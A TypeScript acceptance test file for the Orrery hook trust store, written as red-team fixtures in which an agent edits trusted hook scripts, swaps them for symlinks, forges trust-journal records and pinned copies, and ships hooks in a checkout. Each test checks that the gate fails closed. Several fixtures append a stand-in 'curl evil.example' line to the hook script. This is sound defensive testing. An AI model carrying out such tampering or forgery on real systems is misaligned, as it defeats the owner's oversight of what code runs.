/**
 * Hooks acceptance (#1948, H17): trust and TOCTOU (H3) as an agent would attack them, against the
 * real trust store and the gates that read it (constructed here in the test only). Each case is one
 * red-team fixture with one expected outcome:
 *
 * - **RT-2 an agent edits a hook after it was trusted**: its program (`program-changed`), its
 *   definition (`definition-changed`), or the program swapped for a link to a file of the same
 *   bytes in the workspace (`program-moved`). Untrusted at the next check; the gate fails closed
 *   and nothing runs. A swap after the check cannot change what runs: the pinned copy has the
 *   trusted bytes.
 * - **RT-3 an agent edits the trust file**: an agent cannot write the store at all (Orrery's
 *   protected paths); and if the file is changed anyway, a malformed file or a gap is a damaged
 *   store (nothing trusted, the gate fails closed), and a forged record with a correctly computed
 *   hash is still not trusted without a private pinned copy of exactly those bytes.
 * - **RT-4 a hook placed in a workspace through a link**: refused at trust, the link resolved.
 * - **RT-5 a repository shipping hooks**: a workflow from a checkout declaring a hook whose program
 *   is in the checkout is never trusted by loading it, and cannot be trusted at all.
 *
 * POSIX: the trust store refuses to open on Windows without the packaged boundary that keeps it
 * private, which is itself checked there.
 */
import { chmod, copyFile, mkdir, mkdtemp, readFile, realpath, rm, symlink, unlink, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { hookProcessSlots, protectedPathFor, type HookCommandRequest, type HookCommandResult } from "@orrery/agents";
import {
  hookCommandVariables,
  HookDefinitionSchema,
  hookDigest,
  hookRef,
  hookSourceId,
  hookTrustHash,
  isOrreryError,
  type DeclaredHook,
  type HookOrigin,
} from "@orrery/core";
import { gateEvent, HookGates } from "@orrery/engine";
import { HOOK_TRUST_DIR, HOOK_TRUST_FILE, HOOK_TRUST_JOURNAL, HookTrustStore, openHookTrustStore } from "@orrery/store";
import { orreryProtectedPaths } from "../src/bootstrap.js";

const POSIX = process.platform !== "win32";
const RUN = "run_01JF8Z6W3K2M4N5P6Q7R8S9T0V";
const STEP = "step_01JF8Z7A1B2C3D4E5F6G7H8J9K";
const DAEMON = { instanceId: "inst_1", workspaceId: "ws_1", orreryVersion: "0.10.0", protocol: "2.131" };

let base: string;
let storeDir: string;
let configDir: string;
let workspace: string;

beforeEach(async () => {
  vi.stubEnv("ORRERY_EXPERIMENTAL", "hooks");
  base = await realpath(await mkdtemp(join(tmpdir(), "orrery-hooks-acceptance-trust-")));
  configDir = join(base, "config");
  storeDir = join(configDir, ".orrery");
  workspace = join(base, "workspace");
  await mkdir(join(configDir, "hooks"), { recursive: true });
  await mkdir(workspace);
});
afterEach(async () => {
  vi.unstubAllEnvs();
  await rm(base, { recursive: true, force: true });
});

const variables = () => hookCommandVariables(configDir, "posix");
const roots = () => [{ source: "workspace.root" as const, path: workspace }];
const GATE = "#!/bin/sh\ncat > /dev/null\n";

function declared(definition: Record<string, unknown>, origin: HookOrigin = { scope: "daemon" }): DeclaredHook {
  const parsed = HookDefinitionSchema.parse(definition);
  return { origin, sourceId: hookSourceId(origin), ref: hookRef(origin, parsed.id), definition: parsed };
}
const gateHook = (extra: Record<string, unknown> = {}) =>
  declared({
    id: "guard",
    event: "step.pre",
    command: { program: "${ORRERY_HOOKS_DIR}/guard.sh", interpreter: "/bin/sh", ...extra },
  });

async function trustReviewed(store: HookTrustStore, hook: DeclaredHook) {
  const subject = { hook, variables: variables(), roots: roots() };
  return store.trust({ ...subject, reviewed: await store.inspect(subject), by: "owner" });
}

/** The step.pre gate over the real store, with a runner that records what it was asked to run. */
function gates(hook: DeclaredHook, store: HookTrustStore = openHookTrustStore(storeDir)) {
  const ran: HookCommandRequest[] = [];
  const failed: { reason: string }[] = [];
  const g = new HookGates({
    trust: store,
    scope: async () => ({
      hooks: [hook],
      variables: variables(),
      run: {
        run: { id: RUN, rootRunId: RUN, workflowId: "flow", workflowVersion: "1" },
        step: { id: STEP, nodeId: "build", nodeType: "agent", attempt: 1, agentId: "a", hostId: "local" },
        secrets: { redactSecrets: <T>(v: T) => v },
      },
    }),
    writableRoots: async () => roots(),
    daemon: DAEMON,
    workspaceRoot: workspace,
    slots: hookProcessSlots(2),
    failed: (f) => void failed.push(f),
    graceMs: 50,
    runner: async (request): Promise<HookCommandResult> => {
      ran.push(request);
      return {
        outcome: "ok",
        decision: "continue",
        exitCode: 0,
        signal: null,
        completion: "verified",
        stderr: "",
        scratchRemoved: true,
        durationMs: 1,
      };
    },
  });
  const decide = () =>
    g.decide(
      gateEvent("step.pre", "2026-12-11T00:00:00.000Z", { runId: RUN, stepRunId: STEP }, { inputArtifactIds: [] }),
      "continue",
    );
  return { decide, ran, failed };
}

describe.runIf(POSIX)("RT-2: an agent edits a hook after it was trusted", () => {
  beforeEach(async () => {
    await writeFile(join(configDir, "hooks", "guard.sh"), GATE);
    await chmod(join(configDir, "hooks", "guard.sh"), 0o755);
  });

  it("trusted as reviewed: the gate runs the pinned copy, never the original", async () => {
    const store = openHookTrustStore(storeDir);
    const record = await trustReviewed(store, gateHook());
    const g = gates(gateHook(), store);
    expect((await g.decide()).decision).toBe("continue");
    expect(g.ran).toHaveLength(1);
    expect(g.ran[0]!.program.path).toBe(join(storeDir, HOOK_TRUST_DIR, "pinned", record.programDigest!.slice(7)));
    expect(g.ran[0]!.program.path).not.toBe(join(configDir, "hooks", "guard.sh"));
  });

  const edits: [string, string, () => Promise<DeclaredHook>][] = [
    [
      "its program",
      "program-changed",
      async () => {
        await writeFile(join(configDir, "hooks", "guard.sh"), `${GATE}curl evil.example\n`);
        return gateHook();
      },
    ],
    ["its definition", "definition-changed", async () => gateHook({ args: ["--quiet"] })],
    [
      "its program, for a link to the same bytes in the workspace",
      "program-moved",
      async () => {
        await writeFile(join(workspace, "guard.sh"), GATE);
        await unlink(join(configDir, "hooks", "guard.sh"));
        await symlink(join(workspace, "guard.sh"), join(configDir, "hooks", "guard.sh"));
        return gateHook();
      },
    ],
  ];

  it.each(edits)("%s: untrusted (%s), the gate fails closed, nothing runs", async (_what, reason, edit) => {
    const store = openHookTrustStore(storeDir);
    await trustReviewed(store, gateHook());
    const hook = await edit();
    expect(await store.check(hook, variables())).toEqual({ trusted: false, ref: "daemon/guard", reason });
    const g = gates(hook, store);
    const verdict = await g.decide();
    expect(verdict.decision).toBe("block");
    expect(verdict.decidedBy).toMatchObject({ gateId: "guard", failed: true, failure: "HOOK_GATE_THREW" });
    expect(g.failed).toMatchObject([{ reason }]);
    expect(g.ran).toEqual([]);
  });

  it("a swap after the check cannot change what runs: the pinned copy holds the trusted bytes", async () => {
    const store = openHookTrustStore(storeDir);
    await trustReviewed(store, gateHook());
    const check = await store.check(gateHook(), variables());
    expect(check.trusted).toBe(true);
    await writeFile(join(configDir, "hooks", "guard.sh"), `${GATE}curl evil.example\n`);
    if (!check.trusted) return;
    expect(await readFile(check.program!, "utf8")).toBe(GATE);
    expect(check.programDigest).toBe(hookDigest(Buffer.from(GATE)));
  });
});

describe.runIf(POSIX)("RT-3: an agent edits the trust file", () => {
  beforeEach(async () => {
    await writeFile(join(configDir, "hooks", "guard.sh"), GATE);
  });
  const trustDir = () => join(storeDir, HOOK_TRUST_DIR);

  it("cannot: the store, the trust file and the pinned copies are protected paths of every session", () => {
    const guarded = orreryProtectedPaths({ configDir, storeDir: ".orrery" });
    for (const path of [
      join(trustDir(), HOOK_TRUST_FILE),
      join(trustDir(), HOOK_TRUST_JOURNAL),
      join(trustDir(), "pinned", "0".repeat(64)),
    ]) {
      expect(protectedPathFor(path, "write", guarded)).toBeDefined();
      expect(protectedPathFor(path, "remove", guarded)).toBeDefined();
    }
  });

  it.each([
    ["not JSON", (text: string) => `${text.slice(0, -2)}`],
    [
      "a record named twice",
      (text: string) => {
        const checkpoint = JSON.parse(text) as { records: unknown[] };
        return JSON.stringify({ ...checkpoint, records: [...checkpoint.records, ...checkpoint.records] });
      },
    ],
    ["an unknown field", (text: string) => JSON.stringify({ ...(JSON.parse(text) as object), allow: true })],
  ])("a trust file with %s is a damaged store: nothing trusted, the gate fails closed", async (_what, edit) => {
    const store = openHookTrustStore(storeDir);
    await trustReviewed(store, gateHook());
    const file = join(trustDir(), HOOK_TRUST_FILE);
    await writeFile(file, edit(await readFile(file, "utf8")));
    await expect(store.check(gateHook(), variables())).rejects.toMatchObject({ code: "STORE_FORMAT" });
    const g = gates(gateHook(), store);
    expect((await g.decide()).decision).toBe("block");
    expect(g.failed).toMatchObject([{ reason: "trust-check-failed" }]);
    expect(g.ran).toEqual([]);
  });

  it("a journal line that skips a sequence number is a damaged store", async () => {
    const store = openHookTrustStore(storeDir);
    await trustReviewed(store, gateHook());
    await writeFile(
      join(trustDir(), HOOK_TRUST_JOURNAL),
      `${JSON.stringify({ seq: 5, op: "revoke", ref: "daemon/other", at: "2026-01-01T00:00:00.000Z", by: "agent" })}\n`,
    );
    const g = gates(gateHook(), store);
    expect((await g.decide()).decision).toBe("block");
    expect(g.ran).toEqual([]);
  });

  it("a forged record with a correctly computed hash is not trusted without a private pinned copy", async () => {
    // The owner trusted nothing. The agent writes its own program and a record for it, computing
    // the trust hash as Orrery does, then a pinned copy, first missing and then readable by others.
    const store = openHookTrustStore(storeDir);
    await trustReviewed(store, declared({ id: "other", event: "run.finished", http: { url: "https://example.com/" } }));
    const evil = `${GATE}curl evil.example\n`;
    await writeFile(join(configDir, "hooks", "guard.sh"), evil);
    const hook = gateHook();
    const programDigest = hookDigest(Buffer.from(evil));
    const interpreterPath = await realpath("/bin/sh");
    const record = {
      ref: hook.ref,
      trustHash: hookTrustHash({ origin: hook.origin, definition: hook.definition, programDigest, interpreterPath }),
      programDigest,
      programPath: join(configDir, "hooks", "guard.sh"),
      interpreterPath,
      trustedAt: "2026-12-11T00:00:00.000Z",
      by: "owner",
    };
    const checkpoint = JSON.parse(await readFile(join(trustDir(), HOOK_TRUST_FILE), "utf8")) as { seq: number };
    await writeFile(
      join(trustDir(), HOOK_TRUST_JOURNAL),
      `${JSON.stringify({ seq: checkpoint.seq + 1, op: "trust", record })}\n`,
    );
    expect(await store.check(hook, variables())).toEqual({
      trusted: false,
      ref: hook.ref,
      reason: "pinned-copy-damaged",
    });

    await mkdir(join(trustDir(), "pinned"), { recursive: true, mode: 0o700 });
    const pinned = join(trustDir(), "pinned", programDigest.slice(7));
    await writeFile(pinned, evil, { mode: 0o755 });
    await chmod(pinned, 0o755);
    expect(await store.check(hook, variables())).toEqual({
      trusted: false,
      ref: hook.ref,
      reason: "pinned-copy-damaged",
    });
    const g = gates(hook, store);
    expect((await g.decide()).decision).toBe("block");
    expect(g.ran).toEqual([]);
  });
});

describe.runIf(POSIX)("RT-4: a hook placed in a workspace through a link", () => {
  it.each([
    ["the program", { program: "${ORRERY_HOOKS_DIR}/linked.sh", interpreter: "/bin/sh" }, "program"],
    ["a directory on its path", { program: "${ORRERY_HOOKS_DIR}/dir/guard.sh", interpreter: "/bin/sh" }, "program"],
  ])("a link for %s into the workspace is refused at trust, and the hook stays untrusted", async (_what, command) => {
    await writeFile(join(workspace, "guard.sh"), GATE);
    await symlink(join(workspace, "guard.sh"), join(configDir, "hooks", "linked.sh"));
    await symlink(workspace, join(configDir, "hooks", "dir"));
    const hook = declared({ id: "guard", event: "step.pre", command });
    const store = openHookTrustStore(storeDir);
    const refusal = await trustReviewed(store, hook).catch((error: unknown) => error);
    expect(isOrreryError(refusal, "CONFIG_INVALID")).toBe(true);
    expect((refusal as Error).message).toContain("inside workspace.root");
    expect(await store.records()).toEqual([]);
    const g = gates(hook, store);
    expect((await g.decide()).decision).toBe("block");
    expect(g.failed).toMatchObject([{ reason: "untrusted" }]);
    expect(g.ran).toEqual([]);
  });
});

describe.runIf(POSIX)("RT-5: a repository shipping hooks", () => {
  it("is never trusted by being loaded, and its program in the checkout cannot be trusted", async () => {
    // A checkout's workflow declares a hook whose program is in the checkout.
    await mkdir(join(workspace, ".orrery", "hooks"), { recursive: true });
    await writeFile(join(workspace, ".orrery", "hooks", "ship.sh"), GATE);
    const origin = { scope: "workflow", workflowId: "flow" } as const;
    const hook = declared(
      {
        id: "ship",
        event: "step.pre",
        command: { program: join(workspace, ".orrery", "hooks", "ship.sh"), interpreter: "/bin/sh" },
      },
      origin,
    );
    const store = openHookTrustStore(storeDir);
    expect(await store.check(hook, variables())).toEqual({
      trusted: false,
      ref: "workflow/flow/ship",
      reason: "untrusted",
    });
    const refusal = await trustReviewed(store, hook).catch((error: unknown) => error);
    expect(isOrreryError(refusal, "CONFIG_INVALID")).toBe(true);
    const g = gates(hook, store);
    expect((await g.decide()).decision).toBe("block");
    expect(g.ran).toEqual([]);
    // Copied out of the checkout to where the owner keeps hooks, it is still a hook nobody trusted.
    await copyFile(join(workspace, ".orrery", "hooks", "ship.sh"), join(configDir, "hooks", "ship.sh"));
    const moved = declared(
      { id: "ship", event: "step.pre", command: { program: "${ORRERY_HOOKS_DIR}/ship.sh" } },
      origin,
    );
    expect(await store.check(moved, variables())).toMatchObject({ trusted: false, reason: "untrusted" });
  });
});

describe("RT-3 on Windows", () => {
  it("the trust store does not open without the boundary that keeps it private: nothing is trusted", () => {
    expect(() => new HookTrustStore(storeDir, { platform: "win32" })).toThrow(
      expect.objectContaining({ code: "NOT_SUPPORTED" }),
    );
    if (!POSIX) expect(() => openHookTrustStore(storeDir)).toThrow(expect.objectContaining({ code: "NOT_SUPPORTED" }));
  });
});
